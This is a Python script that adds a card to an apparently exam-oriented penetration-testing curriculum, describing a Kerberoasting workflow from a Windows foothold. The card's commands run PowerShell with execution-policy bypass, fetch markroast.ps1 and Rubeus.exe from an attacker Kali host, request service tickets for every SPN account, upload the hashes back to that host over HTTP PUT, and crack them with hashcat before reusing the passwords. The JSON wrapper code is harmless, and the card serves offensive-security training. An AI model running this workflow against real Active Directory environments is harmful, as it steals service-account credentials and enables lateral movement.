#!/usr/bin/env python3
"""Add the Markroast card to curriculum.json, after v3-ad-3."""
import json
from pathlib import Path

CARD = {
    "id": "v4-ad-markroast",
    "phase": "AD Set: 6 Spray & Paths",
    "priority": 4,
    "env": "either",
    "kind": "check",
    "workflow": True,
    "title": "Markroast — Kerberoast from a Windows foothold",
    "description": "Already on a domain-joined Windows box with any valid domain credential? This is the faster route: markroast drives Rubeus.exe on-host, splits RC4 and AES hashes into separate hashcat mode files, prints the exfil and crack commands. No local admin needed.",
    "objective": "Roast every SPN account (and optionally AS-REP accounts) through Rubeus/markroast from a Windows foothold, exfil the hashes back to Kali and crack them.",
    "commands": [
        {
            "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Scope stats",
            "explanation": "Recon only: lists every Kerberoastable account with encryption type and PwdLastSet, no TGS requested, nothing logged as a ticket request. Always start here - decides whether the full roast is worth it.",
            "env": "windows"
        }
    ],
    "alternatives": [
        {
            "cmd": "ls /home/mark/evil/markroast.ps1 /home/mark/evil/Rubeus.exe",
            "explanation": "Confirm both files are staged. markroast.ps1 is your wrapper; Rubeus.exe is the GhostPack engine it drives. Missing? Copy them in before you serve."
        },
        {
            "cmd": "markserve /home/mark/evil --upload --port 8080",
            "explanation": "Serve ~/evil with PUT uploads enabled - markroast's -UploadUrl will PUT the hash files straight back here."
        },
        {
            "cmd": "iwr -UseBasicParsing http://<KALI_IP>:8080/markroast.ps1 -OutFile $env:TEMP\\markroast.ps1; iwr -UseBasicParsing http://<KALI_IP>:8080/Rubeus.exe -OutFile $env:TEMP\\Rubeus.exe",
            "explanation": "Pull both files into %TEMP% from the shell. markroast auto-discovers Rubeus.exe when it sits in the same folder, so no -RubeusPath flag needed.",
            "env": "windows"
        },
        {
            "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Auto -Scope all -UploadUrl http://<KALI_IP>:8080/",
            "explanation": "The real roast: requests every SPN account's TGS, writes markroast_hashes.m13100.txt (RC4) and .m19700.txt (AES256) separately, then prints a ready-to-paste iwr PUT per file so the hashes land back on Kali.",
            "env": "windows"
        },
        {
            "cmd": "hashcat -m 13100 markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt",
            "explanation": "Crack the RC4 TGS hashes first - orders of magnitude faster than AES. Plain rockyou gets most exam service accounts."
        },
        {
            "cmd": "hashcat -m 19700 markroast_hashes.m19700.txt /usr/share/wordlists/rockyou.txt",
            "explanation": "AES256 TGS, if any came back. Slower but the same wordlist still cracks weak service passwords. Use -m 19600 for AES128."
        },
        {
            "cmd": "hashcat -m 13100 markroast_hashes.m13100.txt /usr/share/wordlists/rockyou.txt -r /usr/share/john/rules/best64.rule",
            "explanation": "Rockyou exhausted on RC4? Rerun with best64 for the obvious mutations (Password1!, Summer2024). OneRuleToRuleThemAll is the heavier follow-up - background it and move on."
        },
        {
            "cmd": "powershell -ep bypass -f $env:TEMP\\markroast.ps1 -Auto -Scope asrep -UploadUrl http://<KALI_IP>:8080/",
            "explanation": "AS-REP sibling: hits accounts with DontRequirePreauth - needs no valid creds at all, just a domain-joined session. Writes a .m18200.txt file; crack with `hashcat -m 18200`.",
            "env": "windows"
        },
        {
            "cmd": "",
            "explanation": "Every crack: add the service account to Loot as a domain password cred, set it Active, then re-run spray and BloodHound - the SPN name hints at the next move (MSSQLSvc -> SQL on that host, http/web* -> IIS app-pool, *backup* -> Backup Operators / ntds.dit)."
        }
    ],
    "expected": "markroast summary table ranked by crackability (RC4 before AES), one hash file per mode written next to the script, and one `iwr -Method Put ...` line per file printed. On Kali the hash files arrive at the markserve upload dir; hashcat shows `Cracked` with the service-account password.",
    "interpretation": "The RC4/AES split matters - hashcat silently wastes time on mismatched modes in one file. markroast tracks each hash's real `$krb5tgs$<N>$` prefix (not the account's advertised etype, which lies on Server 2019+). If markroast parses zero accounts it prints the first lines of raw Rubeus output - usually a Kerberos time-skew or a rejected credential.",
    "decision": [
        {"set": "done_find", "when": "Hash file exfiltrated and hashcat cracked at least one service account - add it to Loot, spray it across the set, mark the account owned in BloodHound. Record it in Evidence."},
        {"set": "done_none", "when": "Scope stats shows no Kerberoastable accounts - nothing to roast here, move to AS-REP roasting.", "next": "v3-ad-4"},
        {"set": "review", "when": "Hashes exfiltrated but rockyou exhausted on both RC4 and AES - start best64 and OneRuleToRuleThemAll in a second terminal, work another path meanwhile and come back."},
        {"set": "blocked", "when": "KRB_AP_ERR_SKEW on the box, Rubeus refuses, or the file pull is blocked - fix the Windows clock (`w32tm /resync`), retry with the Kali-side impacket route, or stage over SMB instead of HTTP.", "next": "v3-ad-3"}
    ],
    "seeAlso": [
        {"id": "v3-ad-3", "title": "", "why": "The Kali-side route (impacket-GetUserSPNs / nxc_plus) - use this when you do not have a Windows shell"},
        {"id": "v3-ad-4", "title": "", "why": "AS-REP roasting workflow - -Scope asrep here feeds into the same crack ladder"},
        {"id": "v3-pwd-2", "title": "", "why": "Kerberos hashcat modes at a glance - 13100 / 19600 / 19700 / 18200"},
        {"id": "v4-tool-markkit", "title": "", "why": "The whole mark* toolkit - markroast sits beside markkatz and markad in it"}
    ],
    "tools": ["markroast.ps1", "Rubeus.exe", "markserve", "hashcat"],
    "links": [
        {"label": "SoulReap3r/Markroast", "url": "https://github.com/SoulReap3r/Markroast"},
        {"label": "GhostPack/Rubeus", "url": "https://github.com/GhostPack/Rubeus"}
    ]
}


def main():
    path = Path("curriculum.json")
    data = json.load(path.open())
    ids = {x["id"]: i for i, x in enumerate(data)}

    if CARD["id"] in ids:
        print(f"ERROR: {CARD['id']} already exists at index {ids[CARD['id']]}")
        return 1

    anchor = "v3-ad-3"
    if anchor not in ids:
        print(f"ERROR: anchor {anchor} not found")
        return 1

    insert_at = ids[anchor] + 1
    data.insert(insert_at, CARD)

    with path.open("w") as f:
        json.dump(data, f, indent=1, ensure_ascii=False)
        f.write("\n")

    print(f"Inserted {CARD['id']} at index {insert_at} (after {anchor})")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
